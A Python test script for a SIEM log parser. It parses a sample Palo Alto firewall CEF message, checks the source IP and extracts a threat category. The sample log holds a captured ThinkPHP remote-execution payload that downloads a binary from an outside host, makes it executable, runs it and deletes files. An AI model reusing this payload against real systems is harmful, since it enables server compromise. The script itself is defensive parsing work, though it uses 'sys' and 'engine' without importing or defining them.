from sqlmodel import Session, select
from backend.shared.models import Settings
from backend.shared.utils import parse_cef, is_internal_ip, extract_threat_category

# Sample log from raw_syslogs.txt
raw_msg = "<12>Dec 31 16:26:13 DestekDC-FW-1.destek.local CEF: 0|Palo Alto#012Networks|PAN-OS|11.2.10|ThinkPHP Remote Command Execution Vulnerability(57904)|THREAT|3|rt=Dec 31 2025 13:26:11 GMT#012deviceExternalId=024109002330 src=49.247.27.122 dst=95.0.11.65 sourceTranslatedAddress=49.247.27.122#012destinationTranslatedAddress=172.16.10.115 cs1Label=Rule cs1=EasyStack Back ve Migration suser= duser= app=web-browsing#012cs3Label=Virtual System cs3=vsys1 cs4Label=Source Zone cs4=TT_INT cs5Label=Destination Zone cs5=EASY-STACK#012deviceInboundInterface=ethernet1/7 deviceOutboundInterface=ae1.1000 cs6Label=LogProfile cs6=SIEM#012cn1Label=SessionID cn1=1301319 cnt=1 spt=42984 dpt=80 sourceTranslatedPort=42984#012destinationTranslatedPort=80 flexString1Label=Flags flexString1=0x402000 proto=tcp act=drop#012request=\"95.0.11.65/index.php?s=/index/%09hink%07pp/invokefunction&function=call_user_func_array&vars[0]=shell_exec&vars[1][]='wget%20http://thepenguins.xyz/bins/x86%20-O%20thonkphp%20;%20chmod%20777%20thonkphp%20;%20./thonkphp%20ThinkPHP%20;%20rm%20-rf%20thinkphp'\" cs2Label=URL Category cs2=medium-risk flexString2Label=Direction flexString2=client-to-server#012PanOSActionFlags=0x0 externalId=7571026967721670130 cat=vulnerability fileId=0 PanOSDGl1=0#012PanOSDGl2=0 PanOSDGl3=0 PanOSDGl4=0#012PanOSVsysName= dvchost=DestekDC-FW-1 PanOSSrcUUID= PanOSDstUUID=#012PanOSTunnelID=0 PanOSMonitorTag= PanOSParentSessionID=0#012PanOSParentStartTime= PanOSTunnelType=N/A PanOSThreatCategory=code-execution#012PanOSContentVer=AppThreat-9053-9815 PanOSAssocID=0 PanOSPPID=4294967295 PanOSHTTPHeader=#012PanOSURLCatList= PanOSRuleUUID=770ec758-4eae-4eb8-acc2-181df57856b7 PanOSHTTP2Con=0#012PanDynamicUsrgrp="

# Find CEF part
cef_index = raw_msg.find('CEF:')
if cef_index != -1:
    message = raw_msg[cef_index:]
else:
    message = raw_msg

print(f"Parsing message: {message[:50]}...")
parsed = parse_cef(message)
print(f"Parsed result: {parsed}")

if not parsed:
    print("Failed to parse CEF")
    sys.exit(1)

log_source_ip = parsed.get('src', '0.0.0.0')
print(f"Source IP: {log_source_ip}")

print(f"Is Internal: {is_internal_ip(log_source_ip)}")

# Test extract_threat_category
raw_threat_name = parsed.get('name', 'Unknown')
if raw_threat_name.upper() == 'THREAT':
    raw_threat_name = parsed.get('device_event_class_id', raw_threat_name)
print(f"Raw Threat Name: {raw_threat_name}")
threat_name = extract_threat_category(raw_threat_name)
print(f"Extracted Threat Category: {threat_name}")

with Session(engine) as session:
    settings = session.exec(select(Settings)).first()
    if settings:
        print(f"Settings found. Allowed IPs: {settings.allowed_syslog_ips}")
    else:
        print("Settings not found.")

